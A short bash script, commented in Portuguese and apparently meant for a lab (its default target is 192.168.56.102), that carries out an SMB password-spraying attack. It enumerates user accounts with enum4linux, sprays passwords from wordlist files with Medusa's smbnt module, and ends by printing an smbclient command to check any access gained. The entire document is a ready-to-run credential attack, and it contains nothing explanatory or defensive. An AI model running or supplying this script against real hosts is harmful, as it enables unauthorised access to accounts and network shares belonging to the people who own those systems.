#!/bin/bash
# Password spraying em SMB com enumeração prévia de usuários
# Uso: ./smb-spray.sh <IP_DO_ALVO>

TARGET="${1:-192.168.56.102}"

echo "[*] Enumerando usuários via enum4linux"
enum4linux -U "$TARGET"

echo "[*] Executando password spraying com Medusa (smbnt)"
medusa -h "$TARGET" \
  -U ../wordlists/users_smb.txt \
  -P ../wordlists/spray_passwords.txt \
  -M smbnt \
  -t 4

echo "[*] Validando acesso encontrado com smbclient"
echo "    smbclient -L $TARGET -U <usuario_valido>"
